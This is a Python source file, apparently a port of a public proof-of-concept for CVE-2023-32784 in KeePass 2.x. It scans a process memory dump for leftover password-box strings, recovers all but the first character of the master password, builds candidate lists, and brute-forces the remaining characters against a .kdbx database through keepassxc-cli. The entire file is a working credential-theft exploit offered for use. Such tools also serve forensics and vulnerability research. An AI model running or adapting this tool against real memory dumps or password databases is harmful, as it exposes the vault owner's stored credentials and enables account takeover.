#!/usr/bin/env python3
# Python port of keepass-password-dumper (CVE-2023-32784).
# Scans a memory dump for KeePass 2.x SecureTextBoxEx leftover strings
# and recovers all master-password characters except the first.
#
# usage:
#   python3 keepass_dumper.py DUMP [--password-candidate FILE] [--kdbx FILE]
#                             [--charset STR]
#                             [--extended] [--max-len N] [--verbose]
#
# With --kdbx, every candidate password (● placeholders expanded over
# the priority-ordered charset) is tried via `keepassxc-cli db-info`.
# Stops on the first hit.

import argparse
import mmap
import subprocess
import sys
import time
from pathlib import Path

PASSWORD_CHAR = "●"
DOT_LOW = 0xCF   # ● low byte in UTF-16 LE
DOT_HIGH = 0x25  # ● high byte in UTF-16 LE

# Frequency-ordered charset: letters (lower then upper), digits, common
# punctuation, then the rest of printable ASCII. Used so the most likely
# candidates are tried first when expanding unknowns.
_LOWER = "abcdefghijklmnopqrstuvwxyz"
_UPPER = "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
_DIGITS = "0123456789"
_COMMON_PUNCT = "!@#$%&*_-+=.,?"
_PRINTABLE = "".join(chr(c) for c in range(0x20, 0x7F))
_REST = "".join(c for c in _PRINTABLE
                if c not in _LOWER + _UPPER + _DIGITS + _COMMON_PUNCT)

PRIORITY_CHARSET = _LOWER + _UPPER + _DIGITS + _COMMON_PUNCT + _REST
_PRIORITY_INDEX = {c: i for i, c in enumerate(PRIORITY_CHARSET)}

# Cap on a single ●-run length. Memory dumps occasionally contain long
# runs of the ● bytes from unrelated data; without a cap we'd build
# absurdly long candidate positions and pollute the result.
MAX_PASSWORD_LEN = 128


def _priority_key(c: str) -> int:
    return _PRIORITY_INDEX.get(c, len(PRIORITY_CHARSET))


def scan(
    data,
    *,
    min_byte: int = 0x20,
    max_byte: int = 0x7E,
    ascii_only: bool = True,
    max_len: int = MAX_PASSWORD_LEN,
    verbose: bool = False,
) -> dict[int, set[str]]:
    """Find KeePass 2.x leftover strings of form ●…●X and record X per
    position. By default only printable-ASCII candidates are accepted
    (low byte 0x20-0x7E, high byte 0x00)."""
    candidates: dict[int, set[str]] = {}
    run_len = 0
    debug = ""
    n = len(data)
    i = 0
    while i < n - 1:
        b0 = data[i]
        b1 = data[i + 1]

        if b0 == DOT_LOW and b1 == DOT_HIGH:
            run_len += 1
            if run_len > max_len:
                run_len = 0
                debug = ""
                i += 2
                continue
            if verbose:
                debug += PASSWORD_CHAR
            i += 2
            continue

        if run_len == 0:
            i += 1
            continue

        position = run_len + 1
        accept = (
            min_byte <= b0 <= max_byte
            and (not ascii_only or b1 == 0x00)
        )
        if accept:
            try:
                ch = bytes([b0, b1]).decode("utf-16-le")
            except UnicodeDecodeError:
                ch = None
            if ch and len(ch) == 1:
                candidates.setdefault(position, set()).add(ch)
                if verbose:
                    print(f"[scan] pos {position}: {debug}{ch}",
                          file=sys.stderr)

        run_len = 0
        debug = ""
        i += 1

    return candidates


def print_summary(candidates: dict[int, set[str]]) -> str:
    print(f'\nPassword candidates per position (unknown = "{PASSWORD_CHAR}"):')
    if not candidates:
        print("  (no leftover strings found)")
        return PASSWORD_CHAR

    max_pos = max(candidates)
    parts: list[str] = [PASSWORD_CHAR]  # position 1 is never recoverable
    print(f"  1: {PASSWORD_CHAR}")
    for pos in range(2, max_pos + 1):
        chars = candidates.get(pos)
        if not chars:
            print(f"  {pos}: {PASSWORD_CHAR}")
            parts.append(PASSWORD_CHAR)
        elif len(chars) == 1:
            c = next(iter(chars))
            print(f"  {pos}: {c}")
            parts.append(c)
        else:
            ordered = sorted(chars, key=_priority_key)
            print(f"  {pos}: {{{', '.join(ordered)}}}")
            parts.append("{" + ",".join(ordered) + "}")

    combined = "".join(parts)
    print(f"\nCombined: {combined}")
    return combined


def generate_pwd_list(candidates: dict[int, set[str]]) -> list[str]:
    """Enumerate password templates. For positions with multiple candidates,
    emit a template per candidate (highest-priority first)."""
    if not candidates:
        return [PASSWORD_CHAR]

    items = sorted(candidates.items())
    results: list[str] = []

    def recurse(idx: int, pwd: str, prev_key: int) -> None:
        if idx == len(items):
            results.append(pwd)
            return
        key, value = items[idx]
        while key != prev_key + 1:
            pwd += PASSWORD_CHAR
            prev_key += 1
        ordered = sorted(value, key=_priority_key)
        for val in ordered:
            recurse(idx + 1, pwd + val, key)

    # Position 1 is always unknown (CVE limitation), prepend ●.
    recurse(0, PASSWORD_CHAR, 1)
    return results


def expand_unknowns(template: str, charset: str):
    """Yield concrete passwords by replacing each ● in template with chars
    from charset, with the leftmost slot varying fastest. With a
    priority-ordered charset, the first yields are the most likely."""
    slots = [i for i, c in enumerate(template) if c == PASSWORD_CHAR]
    if not slots:
        yield template
        return

    chars = list(template)
    base = len(charset)
    total = base ** len(slots)
    for idx in range(total):
        rem = idx
        for slot in slots:
            chars[slot] = charset[rem % base]
            rem //= base
        yield "".join(chars)


def try_password(kdbx_path: Path, password: str) -> bool:
    proc = subprocess.run(
        ["keepassxc-cli", "db-info", "-q", str(kdbx_path)],
        input=password,
        capture_output=True,
        text=True,
    )
    return proc.returncode == 0


def _progress_bar(frac: float, width: int = 24) -> str:
    filled = int(frac * width)
    return "[" + "#" * filled + "-" * (width - filled) + "]"


def _fmt_eta(seconds: float) -> str:
    if seconds == float("inf") or seconds != seconds:
        return "??"
    if seconds < 60:
        return f"{seconds:.0f}s"
    m, s = divmod(int(seconds), 60)
    if m < 60:
        return f"{m}m{s:02d}s"
    h, m = divmod(m, 60)
    return f"{h}h{m:02d}m"


def bruteforce(
    kdbx_path: Path,
    templates: list[str],
    charset: str,
    *,
    quiet: bool = False,
) -> str | None:
    total = sum(len(charset) ** t.count(PASSWORD_CHAR) for t in templates)
    started = time.monotonic()
    done = 0
    last_print = 0.0

    def render() -> None:
        elapsed = time.monotonic() - started
        rate = done / elapsed if elapsed > 0 else 0.0
        remaining = total - done
        eta = remaining / rate if rate > 0 else float("inf")
        frac = done / total if total else 1.0
        sys.stdout.write(
            f"\r{_progress_bar(frac)} {done}/{total} "
            f"({100 * frac:5.1f}%) {rate:5.1f}/s ETA {_fmt_eta(eta)}   "
        )
        sys.stdout.flush()

    try:
        for template in templates:
            for candidate in expand_unknowns(template, charset):
                done += 1
                if not quiet:
                    now = time.monotonic()
                    if now - last_print > 0.2:
                        render()
                        last_print = now
                if try_password(kdbx_path, candidate):
                    if not quiet:
                        sys.stdout.write("\n")
                    print(f"[+] FOUND: {candidate}")
                    return candidate
    finally:
        if not quiet:
            render()
            sys.stdout.write("\n")
    return None


def print_args_table(args: argparse.Namespace) -> None:
    rows = [(k, "(none)" if v is None else str(v)) for k, v in vars(args).items()]
    max_val = 60
    rows = [(k, v if len(v) <= max_val else v[: max_val - 3] + "...") for k, v in rows]

    name_w = max(len("Argument"), *(len(k) for k, _ in rows))
    val_w = max(len("Value"), *(len(v) for _, v in rows))

    top = "+" + "-" * (name_w + 2) + "+" + "-" * (val_w + 2) + "+"
    print(top)
    print(f"| {'Argument'.ljust(name_w)} | {'Value'.ljust(val_w)} |")
    print(top)
    for k, v in rows:
        print(f"| {k.ljust(name_w)} | {v.ljust(val_w)} |")
    print(top)


def main(argv: list[str]) -> int:
    parser = argparse.ArgumentParser(
        description="KeePass 2.x master-password dumper (CVE-2023-32784).",
    )
    parser.add_argument("dump", help="Memory dump file (raw bytes scanned).")
    parser.add_argument(
        "--password-candidate", "-p", metavar="FILE",
        help="Output path for the password candidate list.",
    )
    parser.add_argument(
        "--kdbx", help="KeePass database to brute-force unknown chars against.",
    )
    parser.add_argument(
        "--charset", default=PRIORITY_CHARSET,
        help="Charset for unknown positions (default: priority-ordered "
             "printable ASCII — letters, digits, common punctuation, rest).",
    )
    parser.add_argument(
        "--extended", action="store_true",
        help="Accept non-ASCII candidates (high UTF-16 byte != 0x00). "
             "Off by default to cut false positives.",
    )
    parser.add_argument(
        "--max-len", type=int, default=MAX_PASSWORD_LEN,
        help=f"Cap on ●-run length (default {MAX_PASSWORD_LEN}).",
    )
    parser.add_argument(
        "--verbose", "-v", action="store_true",
        help="Print every scan match to stderr.",
    )
    args = parser.parse_args(argv[1:])
    print_args_table(args)

    dump_path = Path(args.dump)
    if not dump_path.is_file():
        print(f"File not found: {dump_path}", file=sys.stderr)
        return 1

    with dump_path.open("rb") as f:
        with mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ) as mm:
            candidates = scan(
                mm,
                ascii_only=not args.extended,
                max_len=args.max_len,
                verbose=args.verbose,
            )

    print_summary(candidates)
    pwd_list = generate_pwd_list(candidates)

    if args.password_candidate:
        Path(args.password_candidate).write_text(
            "\n".join(pwd_list) + "\n", encoding="utf-8"
        )
        print(
            f"\n{len(pwd_list)} template(s) written to {args.password_candidate} "
            f"(unknown chars = {PASSWORD_CHAR})"
        )

    if args.kdbx:
        kdbx_path = Path(args.kdbx)
        if not kdbx_path.is_file():
            print(f"KDBX file not found: {kdbx_path}", file=sys.stderr)
            return 1
        total_combos = sum(
            len(args.charset) ** t.count(PASSWORD_CHAR) for t in pwd_list
        )
        print(
            f"\nBruteforcing {len(pwd_list)} template(s) against {kdbx_path} "
            f"({total_combos} combinations over a {len(args.charset)}-char charset)..."
        )
        result = bruteforce(kdbx_path, pwd_list, args.charset)
        if result is None:
            print("[-] No password matched.")
            return 1
        return 0

    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
